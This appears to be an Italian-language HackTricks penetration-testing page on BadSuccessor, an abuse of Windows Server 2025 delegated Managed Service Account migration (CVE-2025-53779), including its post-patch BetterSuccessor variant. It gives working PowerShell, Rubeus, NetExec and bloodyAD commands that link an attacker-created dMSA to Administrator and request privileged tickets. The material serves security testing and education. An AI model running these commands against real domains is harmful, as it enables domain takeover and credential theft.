# BadSuccessor

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

**BadSuccessor** sfrutta il flusso di migrazione degli **account di servizio gestiti delegati** (**dMSA**) introdotto in **Windows Server 2025**. Un dMSA può essere collegato a un account legacy tramite **`msDS-ManagedAccountPrecededByLink`** e attraversare gli stati di migrazione memorizzati in **`msDS-DelegatedMSAState`**. Se un utente malintenzionato può creare un dMSA in un'unità organizzativa scrivibile e controllare tali attributi, il KDC può rilasciare ticket per il dMSA controllato dall'utente malintenzionato con il **contesto di autorizzazione dell'account collegato**.<sup>[[2]](#references)</sup>

In pratica, ciò significa che un utente con privilegi limitati, che dispone solo di diritti delegati sull'unità organizzativa, può creare un nuovo dMSA, associarlo a `Administrator`, completare lo stato di migrazione e quindi ottenere un TGT il cui PAC contiene gruppi privilegiati come **Domain Admins**.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="dmsa-migration-details-that-matter"></span>Dettagli sulla migrazione dMSA rilevanti

- dMSA è una funzionalità di **Windows Server 2025** .
- `Start-ADServiceAccountMigration` imposta la migrazione sullo stato **avviato** .
- `Complete-ADServiceAccountMigration` imposta la migrazione sullo stato **completato** .
- `msDS-DelegatedMSAState = 1` indica che la migrazione è stata avviata.
- `msDS-DelegatedMSAState = 2` indica che la migrazione è stata completata.
- Durante una migrazione legittima, il dMSA dovrebbe sostituire in modo trasparente l'account dismesso, perciò KDC/LSA mantengono gli accessi di cui l'account precedente già disponeva.<sup>[[3]](#references)</sup>

Microsoft Learn segnala inoltre che durante la migrazione l'account originale viene associato al dMSA e che quest'ultimo dovrebbe poter accedere alle stesse risorse dell'account precedente.<sup>[[3]](#references)</sup> È proprio questa l'ipotesi di sicurezza che BadSuccessor sfrutta.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements"></span>Requisiti

1. Un dominio in cui **esiste un dMSA**, il che significa che il supporto per **Windows Server 2025** è presente sul lato AD.
2. L'utente malintenzionato può **creare** oggetti `msDS-DelegatedManagedServiceAccount` in una determinata unità organizzativa oppure dispone di diritti equivalenti e ampi per creare oggetti figlio al suo interno.
3. L'utente malintenzionato può **modificare** gli attributi dMSA pertinenti oppure controlla completamente il dMSA appena creato.
4. L'utente malintenzionato può richiedere ticket Kerberos da un contesto aggiunto al dominio o tramite un tunnel che raggiunge LDAP/Kerberos.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="practical-checks"></span>Verifiche pratiche

Il segnale operativo più chiaro consiste nel verificare il livello del dominio/della foresta e confermare che nell'ambiente sia già in uso il nuovo stack Server 2025:

```powershell
Get-ADDomain | Select Name,DomainMode
Get-ADForest | Select Name,ForestMode
```

Se trovi valori come `Windows2025Domain` e `Windows2025Forest`, considera **l'abuso di BadSuccessor / della migrazione dMSA** una verifica prioritaria.

Puoi anche enumerare, con strumenti pubblici, le unità organizzative scrivibili a cui sono stati delegati i diritti di creazione di dMSA:<sup>[[1]](#references)</sup>

```powershell
.\Get-BadSuccessorOUPermissions.ps1
```

```bash
netexec ldap <dc> -u <user> -p '<pass>' -M badsuccessor
```

## <span class="translation-source-anchor" id="abuse-flow"></span>Flusso di abuso

1. Crea un dMSA in un'OU in cui disponi di diritti delegati per creare oggetti figlio.
2. Imposta **`msDS-ManagedAccountPrecededByLink`** sul DN di un account privilegiato, ad esempio `CN=Administrator,CN=Users,DC=corp,DC=local`.
3. Imposta **`msDS-DelegatedMSAState`** su `2` per contrassegnare la migrazione come completata.
4. Richiedi un TGT per il nuovo dMSA e usa il ticket restituito per accedere ai servizi con privilegi.<sup>[[2]](#references)</sup>

Esempio PowerShell:<sup>[[2]](#references)</sup>

```powershell
New-ADServiceAccount -Name attacker_dMSA -DNSHostName host.corp.local -Path "OU=Delegated,DC=corp,DC=local"
Set-ADServiceAccount attacker_dMSA -Add @{
    msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=corp,DC=local"
}
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Esempi di richiesta del ticket e strumenti operativi:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
Rubeus.exe asktgs /targetuser:attacker_dMSA$ /service:krbtgt/corp.local /dmsa /opsec /nowrap /ptt /ticket:<machine_tgt>
netexec ldap <dc> -u <user> -p '<pass>' -M badsuccessor -o TARGET_OU='OU=Delegated,DC=corp,DC=local' DMSA_NAME=attacker TARGET_ACCOUNT=Administrator
```

## <span class="translation-source-anchor" id="why-this-is-more-than-privilege-escalation"></span>Perché non si tratta solo di un'escalation dei privilegi

Durante una migrazione legittima, Windows deve anche consentire al nuovo dMSA di gestire i ticket emessi per l'account precedente prima del passaggio. Per questo il materiale dei ticket relativo ai dMSA può includere chiavi **correnti** e **precedenti** nel flusso **`KERB-DMSA-KEY-PACKAGE`** .<sup>[[2]](#references)</sup>

In una migrazione fittizia controllata da un aggressore, questo comportamento può trasformare BadSuccessor in:<sup>[[2]](#references)</sup>

- **Escalation dei privilegi** tramite ereditarietà dei SID dei gruppi privilegiati nel PAC.
- **Esposizione di materiale di credenziali** , poiché la gestione delle chiavi precedenti può esporre materiale equivalente all'hash RC4/NT del predecessore nei flussi di lavoro vulnerabili.

Questa tecnica è quindi utile sia per assumere direttamente il controllo del dominio sia per operazioni successive, come il pass-the-hash o una compromissione più ampia delle credenziali.

## <span class="translation-source-anchor" id="bettersuccessor-after-the-kdc-patch"></span>BetterSuccessor dopo la patch del KDC

Il KDC con patch convalida entrambi i lati di una migrazione dMSA. Oltre a `msDS-ManagedAccountPrecededByLink` e allo stato di migrazione del dMSA, il predecessore deve rimandare al dMSA tramite `msDS-SupersededManagedAccountLink` e avere un `msDS-SupersededServiceAccountState` compatibile. Un collegamento unidirezionale ora non è più valido; un account che può solo creare un dMSA non può designare un predecessore qualsiasi. Con `CreateChild` per un dMSA in un'OU **e** accesso effettivo in scrittura agli attributi di migrazione dell'account di destinazione selezionato, un aggressore può stabilire il collegamento reciproco. Il ticket dMSA risultante può includere il contesto di autorizzazione del predecessore ed esporne le chiavi nel pacchetto di chiavi dMSA. Si tratta di un percorso mirato per l'accesso alle credenziali e l'amplificazione dei privilegi, non della prova che il comportamento originale di BadSuccessor con destinazione arbitraria sia ancora sfruttabile sui controller di dominio con patch.<sup>[[5]](#references)[[6]](#references)</sup>

In un ambiente di laboratorio in cui è confermato l'accesso in scrittura all'account di destinazione, `bloodyAD` può creare il dMSA ed eseguire le scritture corrispondenti per la migrazione. Richiedi il ticket dMSA usando il materiale Kerberos restituito e verifica le autorizzazioni effettive dell'account di destinazione prima di presumere che i suoi privilegi o il suo hash siano stati recuperati. Il nome del sottocomando `badSuccessor` dello strumento non implica che sia ancora possibile usare il comportamento unidirezionale non corretto.<sup>[[7]](#references)</sup>

```bash
KRB5CCNAME=operator.ccache bloodyAD -d example.local --host dc.example.local -k add badSuccessor test_dmsa --ou 'OU=DMSAHolder,DC=example,DC=local' -t 'CN=Target User,OU=Users,DC=example,DC=local'
```

## <span class="translation-source-anchor" id="notes-on-patch-status"></span>Note sullo stato delle patch

Il comportamento originale di BadSuccessor **non è solo un problema teorico dell'anteprima del 2025**. Microsoft gli ha assegnato l'identificativo **CVE-2025-53779** e ha pubblicato un aggiornamento di sicurezza nell'**agosto 2025**.<sup>[[4]](#references)</sup> Documenta questo attacco per:

- **laboratori / CTF / esercitazioni di compromissione simulata**
- **ambienti Windows Server 2025 senza patch**
- **convalida delle deleghe OU e dell’esposizione dMSA durante le valutazioni**

Non presumere che un dominio Windows Server 2025 sia vulnerabile solo perché è presente dMSA; verifica il livello delle patch ed esegui test con cautela.

## <span class="translation-source-anchor" id="tools"></span>Strumenti

- [strumenti Akamai BadSuccessor](https://github.com/akamai/BadSuccessor)
- [SharpSuccessor](https://github.com/logangoins/SharpSuccessor)
- [modulo `badsuccessor` di NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [HTB: Eighteen - abuso di dMSA BadSuccessor per ottenere Domain Admin (0xdf)](https://0xdf.gitlab.io/2026/04/11/htb-eighteen.html)
- [2] [Akamai - BadSuccessor: abuso di dMSA per elevare i privilegi in Active Directory](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [3] [Microsoft Learn - Panoramica degli account del servizio gestiti delegati](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/delegated-managed-service-accounts/delegated-managed-service-accounts-overview)
- [4] [Centro di risposta di sicurezza Microsoft - CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)
- [5] [Akamai - BadSuccessor è morto, lunga vita a BadSuccessor(?)](https://www.akamai.com/blog/security-research/badsuccessor-is-dead-analyzing-badsuccessor-patch)
- [6] [Altered Security - BetterSuccessor: continuare ad abusare di dMSA dopo la patch](https://www.alteredsecurity.com/post/bettersuccessor-still-abusing-dmsa-for-privilege-escalation-badsuccessor-after-patch)
- [7] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../../banners/hacktricks-training.md}}
